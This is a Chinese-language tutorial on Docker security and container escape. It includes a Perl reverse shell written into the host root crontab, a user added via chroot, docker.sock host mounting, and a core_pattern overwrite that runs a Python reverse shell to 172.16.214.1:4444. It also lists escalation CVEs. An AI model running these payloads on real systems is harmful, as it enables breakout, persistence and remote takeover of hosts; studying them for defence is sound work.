---
title: 云原生-docker安全
date: 2026-12-09 23:00:00 +08:00
tags:
  - Docker
  - 云原生安全
  - 容器逃逸
categories:
  - 云原生安全
---

# 云原生-docker安全

虚拟机：虚拟的是硬件

Docker：虚拟的是操作系统运行环境（OS-level virtualization）

docker与虚拟机类似，不同点在于docker是虚拟了操作系统而虚拟机是虚拟化了硬件资源，Docker容器 没有自己的内核。

所有容器共享 宿主机 Linux Kernel。

核心技术是：

Namespace → 资源隔离

Cgroups → 资源限制

UnionFS → 分层文件系统

Docker只是给应用提供：

进程空间
文件系统
网络
用户

好比如虚拟机就是一栋楼里面的很多不同房子而容器就是很多不同房子中的不同房间。每个房子有自己单独的水电，但是每个房间是共用同一个房子的水电。

## 安全问题

docker安全主要在于逃逸，从虚拟化的容器中来到宿主机。

### 判断是否在docker容器中

#### 根目录

根目录下存在.dockerenv

![image](/img/docker/image-20261209-230001.png)

#### 命令

```
cat /proc/1/cgroup | grep -qi docker && echo "Is Docker" || echo "Not Docker"
env | grep container #检查返回是否含有docker
```

### 逃逸

#### 特权模式运行

先用特权模式运行起来一个容器

```
docker run -it --privileged <image_name> /bin/bash
```

cat /proc/self/status | grep CapEff查看结果，如果是以特权模式启动的话，CapEff 对应的掩码值应该为0000003fffffffff 或者是 0000001fffffffff。

![image](/img/docker/image-20261209-230002.png)

先查看挂载信息。

fdisk -l，找到宿主机的磁盘文件，一般在/dev/sda，这里是windows场景，磁盘文件分类较多。

![image](/img/docker/image-20261209-230003.png)

然后在docker容器里面创建一个目录，挂载到磁盘上

![image](/img/docker/image-20261209-230004.png)

linux场景下特权模式逃逸方式：

```
方法一：
echo $'*/1 * * * * perl -e \'use Socket;$i="172.16.214.1";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};\'' >> /test/var/spool/cron/crontabs/root
方法二：
mount /dev/sda1 /mnt
chroot /mnt adduser john
方法三：
写ssh公钥
```

#### 危险挂载

##### 挂载Socket

Docker Socket 用来与守护进程通信即查询信息或者下发命令。

搭建

创建一个容器并挂载 /var/run/docker/sock 文件

```
docker run -itd --name with_docker_sock -v /var/run/docker.sock:/var/run/docker.sock ubuntu
```

在容器内安装 Docker 命令行客户端

```
docker exec -it with_docker_sock /bin/bash
apt-get update
apt-get install curl
curl -fsSL https://get.docker.com/ | sh
```

检测

```
ls -lah /var/run/docker.sock
```

如果存在这个文件，说明漏洞可能存在

复现

在容器内部创建一个新的容器，并将宿主机目录挂载到新的容器内部

```
docker run -it -v /:/host ubuntu /bin/bash
```

![image](/img/docker/image-20261209-230005.png)

##### 挂载procfs

创建一个容器并挂载 /proc 目录

```
docker run -it -v /proc/sys/kernel/core_pattern:/host/proc/sys/kernel/core_pattern ubuntu
```

如果找到两个 core_pattern 文件，那可能就是挂载了宿主机的 procfs

```
find / -name core_pattern
```

![image](/img/docker/image-20261209-230006.png)

找到当前容器在宿主机下的绝对路径

```
cat /proc/mounts | xargs -d ',' -n 1 | grep workdir
```

![image](/img/docker/image-20261209-230007.png)

这就表示当前绝对路径为

```
/var/lib/docker/overlay2/5717cb9154218ec49579ae338cd1c236694d6a377d61fd6d17e11e49d1b1baad/merged
```

安装 vim 和 gcc

```
apt-get update -y && apt-get install vim gcc -y
vim /tmp/.t.py
```

创建一个反弹 Shell 的 py 脚本

```
#!/usr/bin/python3
import  os
import pty
import socket
lhost = "172.16.214.1"
lport = 4444
def main():
   s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
   s.connect((lhost, lport))
   os.dup2(s.fileno(), 0)
   os.dup2(s.fileno(), 1)
   os.dup2(s.fileno(), 2)
   os.putenv("HISTFILE", '/dev/null')
   pty.spawn("/bin/bash")
   # os.remove('/tmp/.t.py')
   s.close()
if __name__ == "__main__":
   main()
```

给 Shell 赋予执行权限

```
chmod 777 .t.py
```

写入反弹 shell 到目标的 proc 目录下

```
echo -e "|/var/lib/docker/overlay2/5717cb9154218ec49579ae338cd1c236694d6a377d61fd6d17e11e49d1b1baad/merged/tmp/.t.py \rcore    " >  /host/proc/sys/kernel/core_pattern
```

在攻击主机上开启一个监听，然后在容器里运行一个可以崩溃的程序

```
vim t.c
#include<stdio.h>
int main(void)  {
   int *a  = NULL;
   *a = 1;
   return 0;
}
gcc t.c -o t
./t
```

![image](/img/docker/image-20261209-230008.png)

#### 漏洞

操作系统漏洞与docker版本过低都会产生漏洞用来提权，常用

```
CVE-2016-5195
CVE-2019-16884
CVE-2021-3493
CVE-2021-22555
CVE-2022-0492
CVE-2022-0847
CVE-2022-23222
```

### 工具

一个集成化工具，快速完成一些环境监测与逃逸漏洞利用

https://github.com/cdk-team/CDK

具体使用说明：https://github.com/cdk-team/CDK/wiki/CDK-Home-CN

![image](/img/docker/image-20261209-230009.png)
